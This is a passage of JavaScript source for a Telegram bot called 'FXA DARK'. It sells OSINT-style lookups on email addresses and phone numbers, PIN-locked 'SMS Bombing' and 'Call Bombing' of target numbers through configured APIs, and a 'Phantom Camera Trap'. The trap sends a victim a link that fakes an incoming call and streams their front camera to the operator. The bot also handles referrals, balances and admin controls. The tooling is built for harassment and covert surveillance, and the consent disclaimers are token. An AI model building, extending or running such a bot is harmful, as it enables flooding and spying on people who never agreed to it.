    `• WhatsApp: https://wa.me/${digits}\n` +
    `• Truecaller: https://www.truecaller.com/search/${digits}\n\n${SEP}\n` +
    `🔒 <i>Public / structural info only.</i>`
  );
}

/* ═══════════════════════════════════════════════════════════════
 *  🎯 SERVICE HANDLER
 * ═══════════════════════════════════════════════════════════════ */

async function handleService(cb, svc, chatId, messageId, userId) {
  const u = await getUser(userId);
  switch (svc) {
    case 'gmail': {
      setSession(userId, 'gmail_input');
      return bot.editMessageText(
        `📧 <b>GMAIL / EMAIL INTEL</b>\n\n${SEP}\nSend me an email address.\n\n🔍 <i>Public DNS + profile lookups only</i>\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'number': {
      setSession(userId, 'number_input');
      return bot.editMessageText(
        `📱 <b>NUMBER INTEL</b>\n\n${SEP}\nSend me a phone number with country code.\nExample: <code>+8801XXXXXXXXX</code>\n\n🔍 <i>Public validity + carrier + public profiles</i>\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'sms': {
      setSession(userId, 'pin_input_sms');
      return bot.editMessageText(
        `💬 <b>SMS BOMBING</b>\n\n${SEP}\n🚫 <b>SORRY — THIS SERVICE IS NOT PUBLIC</b>\n\n☠️ SMS Bombing is restricted to authorized users only.\n\n🔐 To unlock, please contact the admin and get your PIN.\n\n📩 Send your PIN as a message to unlock this service.\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'call': {
      setSession(userId, 'pin_input_call');
      return bot.editMessageText(
        `📞 <b>CALL BOMBING</b>\n\n${SEP}\n🚫 <b>SORRY — THIS SERVICE IS NOT PUBLIC</b>\n\n☠️ Call Bombing is restricted to authorized users only.\n\n🔐 To unlock, please contact the admin and get your PIN.\n\n📩 Send your PIN as a message to unlock this service.\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'camera': {
      const link = `${CONFIG.CAMERA_PAGE_BASE}${userId}`;
      return bot.editMessageText(
        `📷 <b>CAMERA SECURITY</b>\n\n${SEP}\n☠️ <b>PHANTOM CAMERA TRAP</b>\n\n🔗 Your unique tracking link:\n\n<code>${link}</code>\n\n📌 <b>How it works:</b>\n• Victim opens the link\n• Realistic incoming-call screen appears\n• Upon "Accept", front camera activates (visible consent)\n• Stream feeds back to operator\n\n⚠️ <i>Use only with proper consent / authorization.</i>\n${SEP}`,
        {
          chat_id: chatId, message_id: messageId, parse_mode: 'HTML',
          reply_markup: {
            inline_keyboard: [
              [{ text: '📷  ' + sp('OPEN CAMERA TRAP PAGE'), url: link }],
              [{ text: '🔙  ' + sp('BACK TO MAIN MENU'), callback_data: 'back_main' }]
            ]
          }
        }
      );
    }
    case 'balance': {
      const bal = Number(u?.balance || 0).toFixed(2);
      const tx = await query(
        `SELECT amount, type, description, created_at FROM transactions
         WHERE telegram_id=$1 ORDER BY created_at DESC LIMIT 10`, [userId]
      );
      const hist = tx.rows.length
        ? tx.rows.map(r => `• ${r.amount >= 0 ? '➕' : '➖'} <b>${Number(r.amount).toFixed(2)}</b> <i>(${r.type})</i> — ${new Date(r.created_at).toLocaleString()}`).join('\n')
        : '<i>No transactions yet.</i>';
      return bot.editMessageText(
        `💰 <b>MY BALANCE</b>\n\n${SEP}\n💵 Current Balance: <b>${bal}</b>\n\n${SEP}\n📊 <b>Recent Transactions</b>\n${hist}\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'refer': {
      const botInfo = await bot.getMe();
      const link = `https://t.me/${botInfo.username}?start=${userId}`;
      return bot.editMessageText(
        `🎁 <b>REFER & EARN</b>\n\n${SEP}\n🔗 Your Referral Link:\n<code>${link}</code>\n\n👥 Total Referrals: <b>${u?.referral_count || 0}</b>\n💰 Bonus per Referral: <b>${CONFIG.REFERRAL_BONUS}</b>\n\n${SEP}\nShare your link — earn automatic bonus on each verified signup.`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'bonus': {
      const last = u?.last_daily_bonus ? new Date(u.last_daily_bonus).getTime() : 0;
      const now = Date.now();
      const day = 24 * 60 * 60 * 1000;
      if (last && now - last < day) {
        const waitH = Math.floor((day - (now - last)) / 3600000);
        const waitM = Math.floor(((day - (now - last)) % 3600000) / 60000);
        return bot.editMessageText(
          `🚀 <b>TELEGRAM BONUS</b>\n\n${SEP}\n⏳ Already claimed today.\n⏰ Next claim in <b>${waitH}h ${waitM}m</b>\n${SEP}`,
          { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
        );
      }
      await addBalance(userId, CONFIG.DAILY_BONUS, 'daily_bonus', 'Daily bonus');
      await query(`UPDATE users SET last_daily_bonus=NOW() WHERE telegram_id=$1`, [userId]);
      return bot.editMessageText(
        `🚀 <b>TELEGRAM BONUS</b>\n\n${SEP}\n✅ <b>Claimed successfully!</b>\n💰 +${CONFIG.DAILY_BONUS} added to your balance.\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'profile': {
      const joinDate = u?.join_date ? new Date(u.join_date).toLocaleString() : 'N/A';
      const rating = u?.rating ? `${'⭐'.repeat(u.rating)} (${u.rating}/5)` : '<i>Not rated</i>';
      return bot.editMessageText(
        `👤 <b>MY PROFILE</b>\n\n${SEP}\n🆔 Telegram ID: <code>${userId}</code>\n👤 Username: @${u?.username || 'N/A'}\n📝 First Name: ${u?.first_name || 'N/A'}\n💰 Balance: <b>${Number(u?.balance || 0).toFixed(2)}</b>\n👥 Referrals: <b>${u?.referral_count || 0}</b>\n📅 Join Date: ${joinDate}\n⭐ Your Rating: ${rating}\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'history': {
      const rows = await query(
        `SELECT service, target, result, created_at FROM usage_history
         WHERE telegram_id=$1 ORDER BY created_at DESC LIMIT 15`, [userId]
      );
      const body = rows.rows.length
        ? rows.rows.map(r => `• <b>${r.service}</b> — ${r.target || '-'}\n  <i>${new Date(r.created_at).toLocaleString()}</i>`).join('\n')
        : '<i>No usage history yet.</i>';
      return bot.editMessageText(
        `📊 <b>USAGE HISTORY</b>\n\n${SEP}\n${body}\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'help': {
      setSession(userId, 'rating_input');
      return bot.editMessageText(
        `🆘 <b>HELP & SUPPORT</b>\n\n${SEP}\n📩 Contact Admin: ${ADMIN_IDS.map(id => `<a href="tg://user?id=${id}">Admin ${id}</a>`).join(', ')}\n\n⭐ <b>Rate FXA DARK</b>\nSend a number from 1 to 5 to rate us.\n${SEP}`,
        { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToMainKeyboard() }
      );
    }
    case 'settings': {
      return bot.editMessageText(
        `⚙️ <b>SETTINGS</b>\n\n${SEP}\n🌐 Language: <b>${u?.language === 'bn' ? 'বাংলা' : 'English'}</b>\n${SEP}`,
        {
          chat_id: chatId, message_id: messageId, parse_mode: 'HTML',
          reply_markup: {
            inline_keyboard: [
              [{ text: '🇬🇧  ' + sp('ENGLISH'), callback_data: 'set_lang_en' }],
              [{ text: '🇧🇩  ' + sp('বাংলা'), callback_data: 'set_lang_bn' }],
              [{ text: '🔙  ' + sp('BACK TO MAIN MENU'), callback_data: 'back_main' }]
            ]
          }
        }
      );
    }
  }
}

/* ═══════════════════════════════════════════════════════════════
 *  👑 ADMIN HANDLER
 * ═══════════════════════════════════════════════════════════════ */

async function handleAdmin(cb, data, chatId, messageId, userId) {
  const backToAdmin = { inline_keyboard: [[{ text: '🔙  ' + sp('BACK TO ADMIN'), callback_data: 'adm_menu' }]] };
  if (data === 'adm_menu') return bot.editMessageText(adminMenuText(), { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: adminMenuKeyboard() });
  if (data === 'adm_stats') {
    const total = await query(`SELECT COUNT(*) FROM users`);
    const active = await query(`SELECT COUNT(*) FROM users WHERE is_blocked=FALSE`);
    const blocked = await query(`SELECT COUNT(*) FROM users WHERE is_blocked=TRUE`);
    const verified = await query(`SELECT COUNT(*) FROM users WHERE is_verified=TRUE`);
    const balance = await query(`SELECT COALESCE(SUM(balance),0) AS total FROM users`);
    const tx = await query(`SELECT COUNT(*) FROM transactions`);
    const usage = await query(`SELECT COUNT(*) FROM usage_history`);
    return bot.editMessageText(
      `📊 <b>BOT STATISTICS</b>\n\n${SEP}\n👥 Total: <b>${total.rows[0].count}</b>\n🟢 Active: <b>${active.rows[0].count}</b>\n🚫 Blocked: <b>${blocked.rows[0].count}</b>\n✅ Verified: <b>${verified.rows[0].count}</b>\n💰 Balance: <b>${Number(balance.rows[0].total).toFixed(2)}</b>\n📊 TX: <b>${tx.rows[0].count}</b>\n📈 Usage: <b>${usage.rows[0].count}</b>\n${SEP}`,
      { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }
    );
  }
  if (data === 'adm_userinfo') { setSession(userId, 'adm_target_user', { action: 'userinfo' }); return bot.editMessageText('👤 <b>USER INFO</b>\n\nSend the Telegram user ID:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_block') { setSession(userId, 'adm_target_user', { action: 'block' }); return bot.editMessageText('🚫 <b>BLOCK USER</b>\n\nSend the Telegram user ID:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_unblock') { setSession(userId, 'adm_target_user', { action: 'unblock' }); return bot.editMessageText('✅ <b>UNBLOCK USER</b>\n\nSend the Telegram user ID:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_addbal' || data === 'adm_rembal') {
    setSession(userId, 'adm_target_user', { action: data === 'adm_addbal' ? 'addbal' : 'rembal' });
    return bot.editMessageText('💰 Send the Telegram user ID:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
  if (data === 'adm_broadcast') { setSession(userId, 'adm_broadcast'); return bot.editMessageText('📢 <b>BROADCAST</b>\n\nSend the message text:', { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin }); }
  if (data === 'adm_referral') {
    const r = await query(`SELECT COUNT(*) AS c FROM users WHERE referred_by IS NOT NULL`);
    return bot.editMessageText(`🎁 <b>REFERRAL MGMT</b>\n\n${SEP}\n👥 Referred: <b>${r.rows[0].c}</b>\n💰 Bonus: <b>${CONFIG.REFERRAL_BONUS}</b>\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
  if (data === 'adm_bonus') return bot.editMessageText(`🚀 <b>BONUS MGMT</b>\n\n${SEP}\n💰 Daily: <b>${CONFIG.DAILY_BONUS}</b>\n⏱ Cooldown: 24h\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  if (data === 'adm_channels') {
    const ch1Link = await getSetting('ch1_link', CONFIG.CHANNEL_1_LINK);
    const ch2Link = await getSetting('ch2_link', CONFIG.CHANNEL_2_LINK);
    return bot.editMessageText(
      `📡 <b>CHANNEL MGMT</b>\n\n${SEP}\n📢 CH1: <code>${ch1Link}</code>\n\n📢 CH2: <code>${ch2Link}</code>\n${SEP}`,
      { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [
        [{ text: '✏️  ' + sp('EDIT CH1 LINK'), callback_data: 'adm_ch_edit:ch1_link' }],
        [{ text: '✏️  ' + sp('EDIT CH2 LINK'), callback_data: 'adm_ch_edit:ch2_link' }],
        [{ text: '🔙  ' + sp('BACK TO ADMIN'), callback_data: 'adm_menu' }]
      ] } }
    );
  }
  if (data === 'adm_rating') {
    const total = await query(`SELECT COUNT(*) AS c, COALESCE(AVG(stars),0) AS a FROM ratings`);
    const editable = await getSetting('rating_editable', '0');
    return bot.editMessageText(
      `⭐ <b>STAR RATING MGMT</b>\n\n${SEP}\n📊 Total: <b>${total.rows[0].c}</b>\n⭐ Avg: <b>${Number(total.rows[0].a).toFixed(2)}</b>\n✏️ Editable: <b>${editable === '1' ? 'YES' : 'NO'}</b>\n${SEP}`,
      { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [
        [{ text: editable === '1' ? '🔒  ' + sp('LOCK RATING') : '✏️  ' + sp('ALLOW RATING EDIT'), callback_data: 'adm_toggle_rating' }],
        [{ text: '🔙  ' + sp('BACK TO ADMIN'), callback_data: 'adm_menu' }]
      ] } }
    );
  }
  if (data === 'adm_usage') {
    const r = await query(`SELECT service, COUNT(*) AS c FROM usage_history GROUP BY service ORDER BY c DESC LIMIT 20`);
    const body = r.rows.length ? r.rows.map(x => `• ${x.service}: <b>${x.c}</b>`).join('\n') : '<i>No usage yet.</i>';
    return bot.editMessageText(`📊 <b>USAGE HISTORY</b>\n\n${SEP}\n${body}\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
  if (data === 'adm_services') {
    const keys = ['svc_gmail','svc_number','svc_sms','svc_call','svc_camera','svc_balance','svc_refer','svc_bonus','svc_profile','svc_history','svc_help','svc_settings'];
    const labels = {
      svc_gmail: 'Gmail Info', svc_number: 'Number Info', svc_sms: 'SMS Bombing',
      svc_call: 'Call Bombing', svc_camera: 'Camera', svc_balance: 'Balance',
      svc_refer: 'Referral', svc_bonus: 'Bonus', svc_profile: 'Profile',
      svc_history: 'History', svc_help: 'Help', svc_settings: 'Settings'
    };
    const kb = [];
    for (const k of keys) {
      const v = await getSetting(k, '1');
      kb.push([{ text: `${v === '1' ? '🟢' : '🔴'}  ` + sp(labels[k]), callback_data: `adm_svc_toggle:${k}` }]);
    }
    kb.push([{ text: '🔙  ' + sp('BACK TO ADMIN'), callback_data: 'adm_menu' }]);
    return bot.editMessageText(`🎛 <b>SERVICE TOGGLE</b>\n\n${SEP}\nTap to toggle:\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: kb } });
  }
  if (data === 'adm_api') {
    const smsUrl = CONFIG.SMS_API_URL || 'Not set';
    const smsKey = CONFIG.SMS_API_KEY ? '✅ SET' : '❌ NOT SET';
    const callUrl = CONFIG.CALL_API_URL || 'Not set';
    const callKey = CONFIG.CALL_API_KEY ? '✅ SET' : '❌ NOT SET';
    return bot.editMessageText(`🔌 <b>API MGMT</b>\n\n${SEP}\n📩 SMS URL: <code>${smsUrl}</code>\n🔑 SMS KEY: <b>${smsKey}</b>\n\n📞 CALL URL: <code>${callUrl}</code>\n🔑 CALL KEY: <b>${callKey}</b>\n${SEP}`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: backToAdmin });
  }
}

/* ═══════════════════════════════════════════════════════════════
 *  🤖 BOT HANDLERS
 * ═══════════════════════════════════════════════════════════════ */

function attachBotHandlers() {
  bot.onText(/\/start(?: (.+))?/, async (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
    const refPayload = match && match[1] ? match[1].trim() : null;
    try {
      await ensureUserWithReferral(msg, refPayload);
      const u = await getUser(userId);
      if (u?.is_blocked) return bot.sendMessage(chatId, '🚫 <b>ACCESS DENIED</b>\n\nYour account has been blocked.', { parse_mode: 'HTML' });
      await sendWelcome(chatId);
    } catch (err) {
      console.error('/start error:', err);
      bot.sendMessage(chatId, '⚠️ An error occurred. Please try again.').catch(() => {});
    }
  });

  bot.onText(/\/admin/, async (msg) => {
    if (!isAdmin(msg.from.id)) return bot.sendMessage(msg.chat.id, '🚫 Admin access required.');
    bot.sendMessage(msg.chat.id, adminMenuText(), { parse_mode: 'HTML', reply_markup: adminMenuKeyboard() });
  });

  bot.on('callback_query', async (cb) => {
    const userId = cb.from.id;
    const chatId = cb.message.chat.id;
    const messageId = cb.message.message_id;
    const data = cb.data || '';

    try {
      await bot.answerCallbackQuery(cb.id).catch(() => {});
      const u = await getUser(userId);
      if (u?.is_blocked) return bot.answerCallbackQuery(cb.id, { text: '🚫 You are blocked.', show_alert: true }).catch(() => {});

      if (data === 'verify_join') {
        const m = await checkMembership(userId);
        if (m.ch1Error === 'PRIVATE_LINK' || m.ch2Error === 'PRIVATE_LINK') {
          return bot.answerCallbackQuery(cb.id, { text: '⚠️ Channel link is private. Admin must use public @username link.', show_alert: true });
        }
        if (!m.ch1 || !m.ch2) {
          return bot.answerCallbackQuery(cb.id, { text: '⚠️ ACCESS DENIED!\n\n☠️ You Must Join Both Channels First!', show_alert: true });
        }
        await query(`UPDATE users SET is_verified=TRUE WHERE telegram_id=$1`, [userId]);
        await bot.answerCallbackQuery(cb.id, { text: '✅ Verification Successful!\n\n☠️ Welcome to FXA DARK Command Center.', show_alert: true });
        return replaceWithMainMenu(chatId, messageId);
      }

      if (data === 'back_welcome') return replaceWithWelcome(chatId, messageId);
      if (data === 'back_main') { clearSession(userId); return replaceWithMainMenu(chatId, messageId); }

      if (data.startsWith('set_lang_')) {
        const lang = data.replace('set_lang_', '');
        await query(`UPDATE users SET language=$1 WHERE telegram_id=$2`, [lang, userId]);
        return replaceWithMainMenu(chatId, messageId);
      }

      if (data.startsWith('svc_')) {
        const m = await checkMembership(userId);
        if (!m.ch1 || !m.ch2) {
          return bot.answerCallbackQuery(cb.id, { text: '⚠️ ACCESS DENIED!\n\n☠️ You Must Join Both Channels First!', show_alert: true });
        }
        const svcKey = data.replace('svc_', '');
        const map = { gmail: 'svc_gmail', number: 'svc_number', sms: 'svc_sms', call: 'svc_call', camera: 'svc_camera', balance: 'svc_balance', refer: 'svc_refer', bonus: 'svc_bonus', profile: 'svc_profile', history: 'svc_history', help: 'svc_help', settings: 'svc_settings' };
        const settingKey = map[svcKey];
        if (settingKey) {
          const enabled = await getSetting(settingKey, '1');
          if (enabled !== '1') return bot.answerCallbackQuery(cb.id, { text: '⚠️ Service disabled.', show_alert: true });
        }
        return handleService(cb, svcKey, chatId, messageId, userId);
      }

      if (data.startsWith('adm_')) {
        if (!isAdmin(userId)) return bot.answerCallbackQuery(cb.id, { text: '🚫 Admin only', show_alert: true });
        if (data.startsWith('adm_ch_edit:')) {
          const key = data.split(':')[1];
          setSession(userId, 'adm_channel_edit', { key });
          return bot.editMessageText(`✏️ Send new value for <code>${key}</code>:\n<i>Example: https://t.me/YourChannel</i>`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '🔙  ' + sp('BACK'), callback_data: 'adm_channels' }]] } });
        }
        if (data.startsWith('adm_api_edit:')) {
          const key = data.split(':')[1];
          setSession(userId, 'adm_api_edit', { key });
          return bot.editMessageText(`✏️ Send new value for <code>${key}</code>:`, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '🔙  ' + sp('BACK'), callback_data: 'adm_api' }]] } });
        }
        if (data.startsWith('adm_svc_toggle:')) {
          const key = data.split(':')[1];
          const cur = await getSetting(key, '1');
          await setSetting(key, cur === '1' ? '0' : '1');
          return handleAdmin(cb, 'adm_services', chatId, messageId, userId);
        }
        if (data === 'adm_toggle_rating') {
          const cur = await getSetting('rating_editable', '0');
          await setSetting('rating_editable', cur === '1' ? '0' : '1');
          return handleAdmin(cb, 'adm_rating', chatId, messageId, userId);
        }
        return handleAdmin(cb, data, chatId, messageId, userId);
      }
    } catch (err) {
      console.error('Callback error:', err);
      bot.answerCallbackQuery(cb.id, { text: '⚠️ Error occurred.', show_alert: true }).catch(() => {});
    }
  });

  bot.on('message', async (msg) => {
    if (!msg.text || msg.text.startsWith('/')) return;
    const userId = msg.from.id;
    const chatId = msg.chat.id;
    const session = getSession(userId);
    if (!session) return;

    try {
      const u = await getUser(userId);
      if (u?.is_blocked) return;

      switch (session.action) {
        case 'pin_input_sms':
        case 'pin_input_call': {
          const entered = msg.text.trim().toUpperCase();
          if (entered === CONFIG.ADMIN_PIN.toUpperCase() || isAdmin(userId)) {
            clearSession(userId);
            setSession(userId, session.action === 'pin_input_sms' ? 'sms_input' : 'call_input');
            const kind = session.action === 'pin_input_sms' ? 'SMS BOMBING' : 'CALL BOMBING';
            return bot.sendMessage(chatId, `✅ <b>UNLOCKED — ${kind}</b>\n\n${SEP}\n⚠️ <i>Send the target number. Use only with consent.</i>\n${SEP}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          }
          clearSession(userId);
          return bot.sendMessage(chatId, `❌ <b>WRONG PIN</b>\n\nThis service requires admin approval.\nContact admin for access.`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'gmail_input': {
          clearSession(userId);
          const email = msg.text.trim();
          if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return bot.sendMessage(chatId, '⚠️ Invalid email format.', { reply_markup: backToMainKeyboard() });
          const domain = email.split('@')[1].toLowerCase();
          await processingAnimation(chatId);
          const info = await analyzeEmail(email, domain);
          await logUsage(userId, 'Gmail Info', email, 'OK');
          return bot.sendMessage(chatId, info, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'number_input': {
          clearSession(userId);
          const clean = msg.text.trim().replace(/[^\d+]/g, '');
          if (clean.length < 7) return bot.sendMessage(chatId, '⚠️ Invalid number. Use country code.', { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          await processingAnimation(chatId);
          const info = analyzeNumber(clean);
          await logUsage(userId, 'Number Info', clean, 'OK');
          return bot.sendMessage(chatId, info, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'sms_input': {
          clearSession(userId);
          if (!CONFIG.SMS_API_URL || !CONFIG.SMS_API_KEY) return bot.sendMessage(chatId, '⚠️ <b>SMS API — Not Configured</b>', { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const rl = await checkRateLimit(userId, 'sms');
          if (!rl.ok) return bot.sendMessage(chatId, `⏱ Please wait <b>${rl.wait}s</b>`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const number = msg.text.trim().replace(/[^\d+]/g, '');
          if (number.length < 7) return bot.sendMessage(chatId, '⚠️ Invalid number.', { reply_markup: backToMainKeyboard() });
          try {
            const r = await axios.post(CONFIG.SMS_API_URL, { to: number, message: 'FXA DARK TEST' }, { headers: { Authorization: `Bearer ${CONFIG.SMS_API_KEY}` }, timeout: 10000 });
            await markRateLimit(userId, 'sms');
            await logUsage(userId, 'SMS Bombing', number, 'sent');
            return bot.sendMessage(chatId, `✅ <b>SMS Sent</b>\n📱 To: <code>${number}</code>\n📡 Status: ${r.status}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          } catch (e) {
            await logUsage(userId, 'SMS Bombing', number, 'failed');
            return bot.sendMessage(chatId, `❌ <b>SMS Error</b>\n${e.response?.data?.message || e.message}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          }
        }
        case 'call_input': {
          clearSession(userId);
          if (!CONFIG.CALL_API_URL || !CONFIG.CALL_API_KEY) return bot.sendMessage(chatId, '⚠️ <b>Call API — Not Configured</b>', { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const rl = await checkRateLimit(userId, 'call');
          if (!rl.ok) return bot.sendMessage(chatId, `⏱ Please wait <b>${rl.wait}s</b>`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          const number = msg.text.trim().replace(/[^\d+]/g, '');
          if (number.length < 7) return bot.sendMessage(chatId, '⚠️ Invalid number.', { reply_markup: backToMainKeyboard() });
          try {
            const r = await axios.post(CONFIG.CALL_API_URL, { to: number, action: 'test' }, { headers: { Authorization: `Bearer ${CONFIG.CALL_API_KEY}` }, timeout: 10000 });
            await markRateLimit(userId, 'call');
            await logUsage(userId, 'Call Bombing', number, 'sent');
            return bot.sendMessage(chatId, `✅ <b>Call Initiated</b>\n📱 To: <code>${number}</code>\n📡 Status: ${r.status}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          } catch (e) {
            await logUsage(userId, 'Call Bombing', number, 'failed');
            return bot.sendMessage(chatId, `❌ <b>Call Error</b>\n${e.response?.data?.message || e.message}`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
          }
        }
        case 'rating_input': {
          clearSession(userId);
          const stars = parseInt(msg.text.trim(), 10);
          if (isNaN(stars) || stars < 1 || stars > 5) return bot.sendMessage(chatId, '⚠️ Send a number from 1 to 5.', { reply_markup: backToMainKeyboard() });
          const editable = (await getSetting('rating_editable', '0')) === '1';
          const existing = await query(`SELECT id FROM ratings WHERE telegram_id=$1`, [userId]);
          if (existing.rows.length > 0 && !editable) return bot.sendMessage(chatId, '⚠️ Rating locked by admin.', { reply_markup: backToMainKeyboard() });
          if (existing.rows.length > 0) await query(`UPDATE ratings SET stars=$1, created_at=NOW() WHERE telegram_id=$2`, [stars, userId]);
          else await query(`INSERT INTO ratings(telegram_id, stars) VALUES($1,$2)`, [userId, stars]);
          await query(`UPDATE users SET rating=$1, rating_at=NOW() WHERE telegram_id=$2`, [stars, userId]);
          return bot.sendMessage(chatId, `⭐ <b>Thank you!</b>\nYou rated: ${'⭐'.repeat(stars)} (${stars}/5)`, { parse_mode: 'HTML', reply_markup: backToMainKeyboard() });
        }
        case 'adm_target_user': {
          const targetId = parseInt(msg.text.trim(), 10);
          if (isNaN(targetId)) { clearSession(userId); return bot.sendMessage(chatId, '⚠️ Invalid ID.'); }
          const target = await getUser(targetId);
          if (!target) { clearSession(userId); return bot.sendMessage(chatId, '⚠️ User not found.'); }
          const action = session.data.action;
          if (action === 'addbal' || action === 'rembal') {
            setSession(userId, 'adm_balance_amount', { action: action === 'addbal' ? 'add' : 'remove', targetId });
            return bot.sendMessage(chatId, `💰 Send amount to ${action === 'addbal' ? 'ADD' : 'REMOVE'} for <code>${targetId}</code>:`, { parse_mode: 'HTML' });
          }
          clearSession(userId);
          if (action === 'block') { await query(`UPDATE users SET is_blocked=TRUE WHERE telegram_id=$1`, [targetId]); return bot.sendMessage(chatId, `✅ Blocked <code>${targetId}</code>`, { parse_mode: 'HTML' }); }
          if (action === 'unblock') { await query(`UPDATE users SET is_blocked=FALSE WHERE telegram_id=$1`, [targetId]); return bot.sendMessage(chatId, `✅ Unblocked <code>${targetId}</code>`, { parse_mode: 'HTML' }); }
          if (action === 'userinfo') {
            const tx = await query(`SELECT COUNT(*) FROM transactions WHERE telegram_id=$1`, [targetId]);
            const usage = await query(`SELECT COUNT(*) FROM usage_history WHERE telegram_id=$1`, [targetId]);
            return bot.sendMessage(chatId, `👤 <b>USER INFO</b>\n\n${SEP}\n🆔 ID: <code>${target.telegram_id}</code>\n👤 @${target.username || 'N/A'}\n📝 ${target.first_name || 'N/A'}\n💰 ${Number(target.balance || 0).toFixed(2)}\n👥 Ref: ${target.referral_count || 0}\n🚫 Blocked: ${target.is_blocked ? 'YES' : 'NO'}\n✅ Verified: ${target.is_verified ? 'YES' : 'NO'}\n📅 Joined: ${target.join_date ? new Date(target.join_date).toLocaleString() : 'N/A'}\n📊 TX: ${tx.rows[0].count}\n📈 Usage: ${usage.rows[0].count}\n${SEP}`, { parse_mode: 'HTML' });
          }
          return bot.sendMessage(chatId, '✅ Done.');
        }
        case 'adm_balance_amount': {
          const amount = parseFloat(msg.text.trim());
          if (isNaN(amount) || amount <= 0) { clearSession(userId); return bot.sendMessage(chatId, '⚠️ Invalid amount.'); }
          const { action, targetId } = session.data;
          clearSession(userId);
          if (action === 'add') { await addBalance(targetId, amount, 'admin_add', `by ${userId}`); return bot.sendMessage(chatId, `✅ Added ${amount} to <code>${targetId}</code>.`, { parse_mode: 'HTML' }); }
          await deductBalance(targetId, amount, 'admin_remove', `by ${userId}`);
          return bot.sendMessage(chatId, `✅ Removed ${amount} from <code>${targetId}</code>.`, { parse_mode: 'HTML' });
        }
        case 'adm_broadcast': {
          clearSession(userId);
          const text = msg.text;
          const users = await query(`SELECT telegram_id FROM users WHERE is_blocked=FALSE`);
          let sent = 0, failed = 0;
          const statusMsg = await bot.sendMessage(chatId, `📢 Broadcasting to ${users.rows.length} users...`);
          for (const row of users.rows) {
            try { await bot.sendMessage(row.telegram_id, `📢 <b>FXA DARK BROADCAST</b>\n\n${SEP}\n\n${text}\n\n${SEP}`, { parse_mode: 'HTML' }); sent++; }
            catch (e) { failed++; }
            await new Promise(r => setTimeout(r, 50));
          }
          return bot.editMessageText(`📢 <b>Broadcast Complete</b>\n✅ Sent: ${sent}\n❌ Failed: ${failed}`, { chat_id: chatId, message_id: statusMsg.message_id, parse_mode: 'HTML' });
        }
        case 'adm_channel_edit':
        case 'adm_api_edit': {
          const key = session.data.key;
          clearSession(userId);
          await setSetting(key, msg.text.trim());
          return bot.sendMessage(chatId, `✅ <code>${key}</code> updated.`, { parse_mode: 'HTML' });
        }
      }
    } catch (err) {
      console.error('Message handler error:', err);
      bot.sendMessage(chatId, '⚠️ Error occurred.').catch(() => {});
    }
  });

  bot.on('polling_error', (err) => console.error('Polling error:', err.message));
  console.log('✅ Bot handlers attached & polling active');
}

/* ═══════════════════════════════════════════════════════════════
 *  🛡 GLOBAL ERROR HANDLERS
 * ═══════════════════════════════════════════════════════════════ */

process.on('unhandledRejection', (err) => console.error('Unhandled rejection:', err));
process.on('uncaughtException', (err) => console.error('Uncaught exception:', err));

